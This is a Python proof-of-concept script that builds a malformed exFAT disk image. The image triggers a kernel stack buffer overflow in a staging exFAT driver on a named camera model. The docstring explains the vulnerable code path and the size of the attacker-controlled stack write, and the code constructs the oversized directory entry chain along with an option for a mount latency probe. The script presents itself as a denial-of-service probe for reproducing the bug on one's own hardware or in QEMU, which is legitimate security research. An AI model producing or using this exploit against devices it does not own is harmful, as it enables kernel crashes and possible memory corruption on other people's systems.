#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""mkpoc.py -- build a structurally valid exFAT image that exercises the
staging exFAT 1.3.0 filename overflow (CVE-2023-4273 class) in the
Panasonic S5M2X kernel.

Vulnerability
    drivers/staging/exfat/exfat_core.c:2644
    exfat_get_uni_name_from_ext_entry() advances the destination pointer by
    15 u16 per name entry, with no check against MAX_NAME_LENGTH. The caller
    (exfat_super.c:1943 ffsReadDir, :1504 ffsReadStat) has
    `struct uni_name_t uni_name` (516 bytes) **on the kernel stack**.
    A file entry with a large `num_ext` therefore produces a linear,
    attacker-controlled stack write of up to ~7.6 KB on readdir()/lookup().

Scope
    This generator exists to test *your own* camera and to reproduce the bug
    in QEMU. The image is a denial-of-service probe, not a weapon: it does not
    contain a payload, a ROP chain, or any code. Do not write it to a card that
    goes into a device you do not own.

Usage
    python mkpoc.py --out poc_readdir.img --size-mb 64
    python mkpoc.py --out poc_big.img --size-mb 65536 --sparse
    python mkpoc.py --out probe.img --upcase-size 0          # latency probe
"""
import argparse
import struct
import sys

SECTOR = 512


def p16(v):
    return struct.pack("<H", v)


def p32(v):
    return struct.pack("<I", v)


def p64(v):
    return struct.pack("<Q", v)


class ExFatBuilder:
    def __init__(self, size_mb=64, cluster_kb=32, num_ext=254,
                 fill=0x41, superfloppy=False, upcase_size=512,
                 bitmap_size=512):
        self.vol_sectors = size_mb * 1024 * 1024 // SECTOR
        self.cluster_kb = cluster_kb
        self.spc_bits = {1: 1, 2: 2, 4: 3, 8: 4, 16: 5, 32: 6, 64: 7,
                         128: 8, 256: 9, 512: 10, 1024: 11, 2048: 12,
                         4096: 13}[cluster_kb]
        self.sector_bits = 9                      # 512-byte logical sectors
        self.clu_size = cluster_kb * 1024
        self.dentries_per_clu = self.clu_size // 32
        self.num_ext = num_ext
        self.fill = fill
        self.superfloppy = superfloppy
        self.upcase_size = upcase_size
        self.bitmap_size = bitmap_size

        # volume layout
        self.fat_offset = 128                     # sectors, volume-relative
        clusters = (self.vol_sectors - 2048) // (self.clu_size // SECTOR)
        fat_sectors = ((clusters + 2) * 4 + SECTOR - 1) // SECTOR
        self.fat_length = max(64, fat_sectors)
        self.clu_offset = 128 + self.fat_length
        self.clu_offset = (self.clu_offset + 7) & ~7     # 8-sector align
        self.num_clusters = (self.vol_sectors - self.clu_offset) // \
                            (self.clu_size // SECTOR)
        self.root_clu = 2
        self.bitmap_clu = 3
        self.upcase_clu = 4

    # ---------------------------------------------------------------- helpers
    def cluster_off(self, clu):
        """cluster number -> byte offset inside the volume"""
        sec = self.clu_offset + (clu - 2) * (self.clu_size // SECTOR)
        return sec * SECTOR

    def dentry_file(self, num_ext, attr=0x20):
        e = bytearray(32)
        e[0] = 0x85                              # TYPE_FILE
        e[1] = num_ext & 0xFF
        struct.pack_into("<H", e, 2, 0)          # checksum (not checked on read)
        struct.pack_into("<H", e, 4, attr)
        return e

    def dentry_stream(self, start_clu=5, size=0, name_len=255, name_hash=0):
        e = bytearray(32)
        e[0] = 0xC0                              # TYPE_STREAM
        e[1] = 0x03                              # contiguous allocation
        e[3] = name_len & 0xFF
        struct.pack_into("<H", e, 4, name_hash)
        struct.pack_into("<Q", e, 8, size)       # valid_size
        struct.pack_into("<I", e, 20, start_clu)
        struct.pack_into("<Q", e, 24, size)      # data_length
        return e

    def dentry_name(self, chars):
        e = bytearray(32)
        e[0] = 0xC1                              # TYPE_EXTEND
        for i, ch in enumerate(chars[:15]):
            struct.pack_into("<H", e, 2 + i * 2, ch)
        return e

    def dentry_bitmap(self):
        e = bytearray(32)
        e[0] = 0x81
        struct.pack_into("<I", e, 20, self.bitmap_clu)
        struct.pack_into("<Q", e, 24, self.bitmap_size)
        return e

    def dentry_upcase(self):
        e = bytearray(32)
        e[0] = 0x82
        struct.pack_into("<I", e, 4, 0)          # wrong checksum -> built-in table
        struct.pack_into("<I", e, 20, self.upcase_clu)
        struct.pack_into("<Q", e, 24, self.upcase_size)
        return e

    def pbr(self):
        b = bytearray(SECTOR)
        b[0:3] = b"\xEB\x76\x90"
        b[3:11] = b"MSWIN4.1"
        # struct bpbex_t starts at offset 11; bpb[0..53) must be zero or the
        # driver treats the volume as VFAT (exfat_super.c:393-407).
        o = 11 + 53
        struct.pack_into("<Q", b, o, 0)                  # vol_offset
        o += 8
        struct.pack_into("<Q", b, o, self.vol_sectors)   # vol_length
        o += 8
        struct.pack_into("<I", b, o, self.fat_offset)
        o += 4
        struct.pack_into("<I", b, o, self.fat_length)
        o += 4
        struct.pack_into("<I", b, o, self.clu_offset)
        o += 4
        struct.pack_into("<I", b, o, self.num_clusters)
        o += 4
        struct.pack_into("<I", b, o, self.root_clu)
        o += 4
        struct.pack_into("<I", b, o, 0x1234ABCD)         # vol_serial
        o += 4
        struct.pack_into("<H", b, o, 0x0100)             # fs_version
        o += 2
        struct.pack_into("<H", b, o, 0)                  # vol_flags
        o += 2
        b[o] = self.sector_bits
        o += 1
        b[o] = self.spc_bits
        o += 1
        b[o] = 1                                         # num_fats (driver only checks != 0)
        o += 1
        b[o] = 0x80                                      # phy_drv_no
        o += 1
        b[o] = 0xFF                                      # perc_in_use
        b[510:512] = b"\x55\xAA"
        return b

    def fat(self):
        n = self.fat_length * SECTOR // 4
        fat = [0] * n
        fat[0] = 0xFFFFFFF8
        fat[1] = 0xFFFFFFFF
        for c in (self.root_clu, self.bitmap_clu, self.upcase_clu):
            if c < n:
                fat[c] = 0xFFFFFFFF
        return struct.pack("<%dI" % n, *fat)

    def root_dir(self):
        """Root cluster: bitmap, upcase, the malicious file entry chain, UNUSED."""
        clu = bytearray(self.clu_size)
        entries = [self.dentry_bitmap(), self.dentry_upcase(),
                   self.dentry_file(self.num_ext), self.dentry_stream()]
        n_name = (self.num_ext + 1) - 2       # file + stream are entries 0 and 1
        for _ in range(n_name):
            entries.append(self.dentry_name([self.fill] * 15))
        assert len(entries) <= self.dentries_per_clu, \
            "too many entries (%d) for one cluster (%d); raise --cluster-kb" % (
                len(entries), self.dentries_per_clu)
        for i, e in enumerate(entries):
            clu[i * 32:(i + 1) * 32] = e
        return bytes(clu)

    def write(self, path, truncate=False, sparse=False):
        part_start = 0 if self.superfloppy else 2048
        total = (part_start + self.vol_sectors) * SECTOR

        f = open(path, "wb")
        if sparse:
            set_sparse(f.fileno())

        def put(off, data):
            f.seek(off)
            f.write(data)

        if not self.superfloppy:
            mbr = bytearray(SECTOR)
            ent = bytearray(16)
            ent[4] = 0x07                        # type 0x07 = exFAT/NTFS
            struct.pack_into("<I", ent, 8, part_start)
            struct.pack_into("<I", ent, 12, self.vol_sectors)
            mbr[446:462] = ent
            mbr[510:512] = b"\x55\xAA"
            put(0, bytes(mbr))

        base = part_start * SECTOR
        put(base + 0, self.pbr())
        put(base + self.fat_offset * SECTOR, self.fat())
        put(base + self.cluster_off(self.root_clu), self.root_dir())

        bm = bytearray(self.bitmap_size)
        for c in (2, 3, 4):
            bm[c // 8] |= 1 << (c % 8)
        put(base + self.cluster_off(self.bitmap_clu), bytes(bm))

        uc = bytearray(self.upcase_size)         # arbitrary; checksum mismatch
        for i in range(0, len(uc), 2):
            struct.pack_into("<H", uc, i, i // 2)
        put(base + self.cluster_off(self.upcase_clu), bytes(uc))

        end = base + self.cluster_off(self.upcase_clu) + self.clu_size
        f.truncate(end if truncate else total)
        f.close()
        return end if truncate else total


def set_sparse(fd):
    """Windows: FSCTL_SET_SPARSE. Failure is non-fatal (the image just uses space)."""
    try:
        import ctypes
        from ctypes import wintypes
        FSCTL_SET_SPARSE = 0x000900C4
        k32 = ctypes.windll.kernel32
        ret = wintypes.DWORD(0)
        k32.DeviceIoControl(wintypes.HANDLE(fd), FSCTL_SET_SPARSE, None, 0,
                            None, 0, ctypes.byref(ret), None)
    except Exception:
        pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="poc_readdir.img")
    ap.add_argument("--size-mb", type=int, default=64)
    ap.add_argument("--cluster-kb", type=int, default=32)
    ap.add_argument("--num-ext", type=int, default=254,
                    help="file entry num_ext; num_entries = num_ext+1; "
                         "255 truncates to 0 in the u8 field (no copy at all)")
    ap.add_argument("--fill", type=lambda x: int(x, 0), default=0x41,
                    help="UTF-16 code unit written into every name entry ('A')")
    ap.add_argument("--upcase-size", type=int, default=512,
                    help="upcase table bytes; 0 makes mount read 8,388,608 sectors "
                         "(~4 GiB) -- a latency probe for 'does Linux mount this?'")
    ap.add_argument("--superfloppy", action="store_true",
                    help="no MBR: the whole image is the exFAT volume")
    ap.add_argument("--truncate", action="store_true",
                    help="stop after the last data cluster (small file, testing only)")
    ap.add_argument("--sparse", action="store_true",
                    help="try to mark the output sparse (large images)")
    args = ap.parse_args()

    b = ExFatBuilder(size_mb=args.size_mb, cluster_kb=args.cluster_kb,
                     num_ext=args.num_ext, fill=args.fill,
                     superfloppy=args.superfloppy, upcase_size=args.upcase_size)
    size = b.write(args.out, truncate=args.truncate, sparse=args.sparse)

    n_name = (b.num_ext + 1) - 2
    print("[+] wrote %s (%d bytes, %.1f MiB)" % (args.out, size, size / 1048576.0))
    print("    volume sectors   : %d (%.1f MiB)"
          % (b.vol_sectors, b.vol_sectors * SECTOR / 1048576.0))
    print("    partition offset : %d sectors" % (0 if args.superfloppy else 2048))
    print("    cluster          : %d KiB (%d entries/cluster)"
          % (args.cluster_kb, b.dentries_per_clu))
    print("    data start       : sector %d (volume-relative)" % b.clu_offset)
    print("    root cluster     : %d -> volume byte 0x%X"
          % (b.root_clu, b.cluster_off(b.root_clu)))
    print("    file num_ext     = %d -> num_entries = %d" % (args.num_ext, args.num_ext + 1))
    print("    name entries     = %d -> stack write of %d u16 (%d bytes)"
          % (n_name, n_name * 15, n_name * 15 * 2))
    if args.num_ext == 255:
        print("    [!!] num_ext=255 -> (u8)(255+1)=0: the driver copies nothing")
    print("\nScope: use on your own camera or in QEMU. This is a DoS probe.")


if __name__ == "__main__":
    sys.exit(main())
